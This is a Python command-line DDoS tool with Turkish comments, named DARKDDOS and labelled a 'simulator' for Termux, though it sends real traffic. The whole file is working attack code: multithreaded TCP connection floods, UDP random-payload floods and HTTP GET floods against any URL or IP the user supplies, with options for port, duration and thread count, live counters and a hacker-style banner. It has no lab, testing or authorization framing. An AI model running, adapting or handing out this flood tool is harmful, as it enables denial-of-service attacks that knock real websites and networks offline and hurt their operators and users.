#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DARKDDOS — Hafif, çoklu protokol DDoS simülatörü (Termux uyumlu)
================================================================
Bir hedefe TCP flood, UDP flood veya HTTP flood atar.
Kullanım:
    python3 darkddos.py -u https://hedef.com -t http -d 30
    python3 darkddos.py -u 192.168.1.10 -t tcp -d 10 -p 8080
    python3 darkddos.py -u 192.168.1.10 -t udp -d 10 -p 53
"""

import argparse
import socket
import threading
import time
import random
import sys

# HTTP flood için
try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

# ------------------------------------------------------------------
# Renkli çıktı (Termux destekli)
# ------------------------------------------------------------------
class C:
    RESET = "\033[0m"
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    CYAN = "\033[96m"
    MAGENTA = "\033[95m"
    BOLD = "\033[1m"


BANNER = f"""
{C.CYAN}{C.BOLD}
  _  ___ _  _  ___  _  _   _    ___  ___
 | |/ / | || |/ _ \\| || | / \\  | __|/ _ \\
 | ' <| |__|| |_| || __ |/ _ \\ | _|| (_) |
 |_||_|\\____/|\\___/|_||_/_/ \\_\\|___|\\___/
{C.RESET}{C.MAGENTA}  :: DARKDDOS :: Hafif Çoklu Protokol Flood v1.0 {C.RESET}
"""


def parse_host_port(url, default_port):
    """Hedefi (host, port) olarak ayrıştırır. URL veya IP kabul eder."""
    url = url.strip()
    if "://" in url:
        url = url.split("://", 1)[1]
    if "/" in url:
        url = url.split("/", 1)[0]
    if ":" in url:
        host, port = url.rsplit(":", 1)
        return host, int(port)
    # Varsayılan port seç
    return url, default_port


# V1.600.0 [3.2]: Thread-safe sayaç — kilitli increment
class ThreadSafeStats:
    """V1.600.0 [3.2]: N thread tarafından güvenle okunan/yazılan sayaç."""
    def __init__(self):
        self._lock = threading.Lock()
        self._sent = 0
        self._failed = 0

    def sent(self):
        with self._lock:
            return self._sent

    def failed(self):
        with self._lock:
            return self._failed

    def inc_sent(self):
        with self._lock:
            self._sent += 1

    def inc_failed(self):
        with self._lock:
            self._failed += 1


def flood_tcp(host, port, duration, stats, stop_event):
    """TCP bağlantı flood. V1.600.0 [3.2]: Thread-safe sayaç."""
    end_time = time.time() + duration
    while not stop_event.is_set() and time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((host, port))
            s.send(b"GET / HTTP/1.1\r\n\r\n")
            s.close()
            stats.inc_sent()
        except Exception:
            stats.inc_failed()


def flood_udp(host, port, duration, stats, stop_event):
    """UDP paket flood. V1.600.0 [3.2]: Thread-safe sayaç."""
    end_time = time.time() + duration
    payload = bytes(random.getrandbits(8) for _ in range(64))
    while not stop_event.is_set() and time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(payload, (host, port))
            s.close()
            stats.inc_sent()
        except Exception:
            stats.inc_failed()


def flood_http(url, duration, stats, stop_event):
    """HTTP flood (requests kütüphanesi ile). V1.600.0 [3.2]: Thread-safe sayaç."""
    if not HAS_REQUESTS:
        print(f"{C.YELLOW}[!] 'requests' kütüphanesi yok: pip install requests{C.RESET}")
        time.sleep(1)
    end_time = time.time() + duration
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 16) DarkDDoS/1.0",
        "Accept": "*/*",
    }
    while not stop_event.is_set() and time.time() < end_time:
        try:
            requests.get(url, headers=headers, timeout=2)
            stats.inc_sent()
        except Exception:
            stats.inc_failed()


def stats_printer(stats, stop_event, host, port, protocol):
    """İstatistikleri ekrana basar. V1.600.0 [3.2]: Thread-safe okuma."""
    while not stop_event.is_set():
        time.sleep(1)
        sent = stats.sent()
        failed = stats.failed()
        total = sent + failed
        rate = sent  # son 1 sn yaklaşık
        print(
            f"\r{C.GREEN}[{protocol.upper()}]{C.RESET} "
            f"{C.BOLD}{host}:{port}{C.RESET} | "
            f"Gönderilen: {C.CYAN}{sent}{C.RESET} | "
            f"Hata: {C.RED}{failed}{C.RESET} | "
            f"Toplam: {total} pkt/s",
            end="",
            flush=True,
        )


def main():
    print(BANNER)

    default_ports = {"tcp": 80, "udp": 53, "http": 80}
    parser = argparse.ArgumentParser(description="DARKDDOS - Hafif DDoS simülatörü")
    parser.add_argument("-u", "--url", required=True, help="Hedef URL veya IP")
    parser.add_argument("-t", "--type", default="tcp", choices=["tcp", "udp", "http"],
                        help="Flood tipi (varsayılan: tcp)")
    parser.add_argument("-d", "--duration", type=int, default=30, help="Süre (saniye)")
    parser.add_argument("-p", "--port", type=int, default=None, help="Port (varsayılan: tipe göre)")
    parser.add_argument("-n", "--threads", type=int, default=10, help="Thread sayısı")
    args = parser.parse_args()

    port = args.port
    if port is None:
        if args.type == "http":
            port = 443 if "https" in args.url else 80
        else:
            port = default_ports[args.type]

    # Hedef ayrıştırma
    if args.type == "http":
        host, port = parse_host_port(args.url, port)
        full_url = args.url if "://" in args.url else f"http://{args.url}"
    else:
        host, port = parse_host_port(args.url, port)
        full_url = f"{host}:{port}"

    print(f"{C.YELLOW}[i]{C.RESET} Hedef     : {C.BOLD}{full_url}{C.RESET}")
    print(f"{C.YELLOW}[i]{C.RESET} Protokol  : {C.BOLD}{args.type.upper()}{C.RESET}")
    print(f"{C.YELLOW}[i]{C.RESET} Süre      : {C.BOLD}{args.duration} sn{C.RESET}")
    print(f"{C.YELLOW}[i]{C.RESET} Thread    : {C.BOLD}{args.threads}{C.RESET}")
    print(f"{C.YELLOW}[i]{C.RESET} Ctrl+C ile durdurulabilir.\n")

    # V1.600.0 [3.2]: Thread-safe sayaç
    stats = ThreadSafeStats()
    stop_event = threading.Event()
    threads = []

    # İstatistik thread'i
    st = threading.Thread(target=stats_printer,
                          args=(stats, stop_event, host, port, args.type), daemon=True)
    st.start()

    # V1.600.0 [3.3]: threads parametresi artık GERÇEK kullanılıyor
    # Flood thread'leri
    for _ in range(args.threads):
        if args.type == "tcp":
            t = threading.Thread(target=flood_tcp,
                                 args=(host, port, args.duration, stats, stop_event),
                                 daemon=True)
        elif args.type == "udp":
            t = threading.Thread(target=flood_udp,
                                 args=(host, port, args.duration, stats, stop_event),
                                 daemon=True)
        else:
            t = threading.Thread(target=flood_http,
                                 args=(full_url, args.duration, stats, stop_event),
                                 daemon=True)
        t.start()
        threads.append(t)

    try:
        # Ana thread süre boyunca bekle
        time.sleep(args.duration)
    except KeyboardInterrupt:
        pass
    finally:
        stop_event.set()
        for t in threads:
            t.join(timeout=2)
        st.join(timeout=2)
        print(f"\n\n{C.MAGENTA}{C.BOLD}[+] Flood bitti.{C.RESET}")
        print(f"    Toplam gönderilen : {C.CYAN}{stats.sent()}{C.RESET}")
        print(f"    Hatalı            : {C.RED}{stats.failed()}{C.RESET}")
        print(f"{C.GREEN}[✓] Kapanış tamamlandı.\n{C.RESET}")


if __name__ == "__main__":
    main()
